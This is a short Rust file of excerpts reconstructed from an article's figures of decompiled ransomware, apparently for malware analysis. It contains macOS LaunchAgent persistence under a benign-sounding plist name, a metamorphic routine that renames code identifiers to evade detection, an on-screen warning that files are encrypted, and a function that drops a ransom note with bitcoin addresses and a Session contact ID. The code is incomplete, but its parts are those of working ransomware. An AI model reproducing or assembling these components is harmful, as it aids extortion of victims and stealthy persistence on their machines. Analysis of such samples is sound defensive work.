// Reconstructed, non-entrypoint excerpts from article figures 1, 7-10, 14-20.
// Source spelling is normalized from decompiler output; original bytes unavailable.
use aes_gcm::{Aes256Gcm, Nonce, aead::{Aead, KeyInit}};
use std::fs::{self, File};
use std::io::Write;

fn startup_destination() -> std::path::PathBuf {
    let directory = dirs::home_dir().unwrap().join("Library/LaunchAgents");
    fs::create_dir_all(&directory).unwrap();
    directory.join("com.network.startup.plist")
}

fn morph_excerpt(source: &str) -> String {
    let start = source.find("// METAMORPHIC_MARKER_START//").unwrap();
    let end = source.find("// METAMORPHIC_MARKER_END").unwrap();
    let pattern = regex::Regex::new(r"\b_[a-zA-Z0-9_]*\b").unwrap();
    pattern.replacen(&source[start..end], 0, "random_ident").into_owned()
}

fn warning(ui: &mut egui::Ui) {
    ui.label(lc!("Some program encrypted your files: documents, music, pictures. They are now locked with strong encryption and can't be recovered without the key."));
}

fn rewrite() -> std::io::Result<()> {
    let desktop = dirs::desktop_dir().expect("Could not find the desktop directory");
    let mut note = File::create(desktop.join("README.txt"))?;
    writeln!(note, "Please send 0.003 BTC to the following address: 1LACmsR1mU6WLKzALMqkLxRjDSNVqoCpzj and also send 0.001 BTC to the following address: bc1qsq2p02m6mtdac7llu798wusrtc9p4mcnu5e9eg for decryption, Then contact dev on Session the Session ID 424234njewjnnjnj812a50659065edc8wewqnjjwnj44343nj4nee344564nj6n3535")?;
    Ok(())
}
